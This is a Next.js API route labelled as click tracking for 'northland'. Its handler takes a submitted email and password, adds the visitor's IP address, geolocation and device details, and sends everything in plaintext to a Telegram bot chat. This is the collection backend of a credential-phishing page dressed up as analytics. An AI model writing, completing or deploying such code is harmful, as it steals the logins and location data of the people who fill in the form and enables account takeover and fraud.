// app/api/track-click/route.ts
import { NextRequest, NextResponse } from 'next/server';
import { UAParser } from 'ua-parser-js'; // npm i ua-parser-js



async function lookupGeo(ip: string) {
  if (ip === 'unknown' || ip.startsWith('127.') || ip.startsWith('::1')) return null;
  const res = await fetch(`https://ipapi.co/${ip}/json/`);
  if (!res.ok) return null;
  return res.json(); // { country_name, region, city, ... }
}



// app/api/track-click/route.ts
async function notifyTelegram(event: {
  page: string; ip: string; browser?: string; os?: string;
  device: string; country?: string; city?: string; timestamp: string;  email?: string; password?: string;
}) {
  const text =
   `🖱️ *Click event for northland*\n` + 
    (event.email ? `Email: ${event.email}\n` : '') + 
    (event.password ? `Password: ${event.password}\n` : '') +
    `Page: ${event.page}\n` +
    `IP: ${event.ip}\n` +
   
    `Device: ${event.device} / ${event.os ?? '?'} / ${event.browser ?? '?'}\n` +
    `Time: ${event.timestamp}`;

  await fetch(`https://api.telegram.org/bot${process.env.TOKEN}/sendMessage`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      chat_id: process.env.ID,
      text,
      parse_mode: 'Markdown',
    }),
  });




}





export async function POST(req: NextRequest) {
  const { page, email, password } = await req.json();


  const ip =
    req.headers.get('x-forwarded-for')?.split(',')[0].trim() ??
    req.headers.get('x-real-ip') ??
    'unknown';

  const userAgent = req.headers.get('user-agent') ?? '';
  const { browser, os, device } = UAParser(userAgent);

  // Geo lookup from IP — see note below
  const geo = await lookupGeo(ip);



  const event = {
    page, ip, email, password,         
    browser: browser.name, os: os.name,
    device: device.type ?? 'desktop', country: geo?.country,
    city: geo?.city, timestamp: new Date().toISOString(),
  };



    await notifyTelegram(event); // fire-and-forget is fine, or await if you want delivery confirmed




  return NextResponse.json({ ok: true });
}